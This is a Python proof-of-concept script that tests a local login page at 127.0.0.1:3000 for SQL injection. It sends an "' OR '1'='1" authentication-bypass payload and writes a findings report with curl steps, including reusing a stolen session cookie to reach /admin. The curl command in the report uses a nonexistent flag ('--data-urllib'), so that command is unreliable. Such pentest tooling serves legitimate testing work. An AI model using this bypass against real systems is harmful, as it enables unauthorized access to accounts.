import requests
import re

def fetch_login_page():
    url = 'http://127.0.0.1:3000/login'
    try:
        response = requests.get(url, timeout=5)
        return response.text
    except Exception as e:
        print(f'Error fetching login page: {e}')
        return ''

def extract_form_fields(html):
    pattern = r'<input[^>]+name=["\']([^"\']+)["\'][^>]*>'
    matches = re.findall(pattern, html)
    unique = list(set(matches))
    return unique[:2]

def test_sqli_payload(user_field, pass_field):
    url = 'http://127.0.0.1:3000/login'
    payload = {
        user_field: "admin",
        pass_field: "' OR '1'='1"
    }
    try:
        response = requests.post(url, data=payload, allow_redirects=False, timeout=5)
        return response.status_code, response.text[:200], response.headers.get('Set-Cookie')
    except Exception as e:
        print(f'Error in POST request: {e}')
        return None, '', None

def write_report(user_field, pass_field, status, body, cookie):
    with open('findings.txt', 'w') as f:
        f.write('SQL Injection Vulnerability Report\n')
        f.write('=' * 30 + '\n\n')
        f.write(f'Endpoint: http://127.0.0.1:3000/login\n')
        f.write(f'Parameters: {user_field}, {pass_field}\n\n')
        f.write('Steps to Reproduce:\n')
        f.write('1. Send POST request with SQLi payload:\n')
        f.write(f'curl -X POST "http://127.0.0.1:3000/login" \\\n')
        f.write(f'  -H "Content-Type: application/x-www-form-urlencoded" \\\n')
        f.write(f'  --data-urllib "{user_field}=admin&{pass_field}=%27%20OR%20%271%27%3D%271"\n\n')
        if cookie:
            f.write('2. Use session cookie to access admin area:\n')
            f.write(f'curl -H "Cookie: {cookie}" http://127.0.0.1:3000/admin\n')
        f.write('\nImpact: Full admin access via authentication bypass.\n')
        f.write('Remediation: Use parameterized queries.\n')

def main():
    html = fetch_login_page()
    if not html:
        print('Could not fetch login page.')
        return
    form_fields = extract_form_fields(html)
    print('Form fields:', form_fields)
    user_field = form_fields[0] if len(form_fields) > 0 else 'username'
    pass_field = form_fields[1] if len(form_fields) > 1 else 'password'
    status, body, cookie = test_sqli_payload(user_field, pass_field)
    if status == 200 or (status == 302 and cookie):
        print('Vulnerability confirmed!')
        write_report(user_field, pass_field, status, body, cookie)
        print('Report saved to findings.txt')
    else:
        print('No vulnerability detected.')

if __name__ == '__main__':
    main()
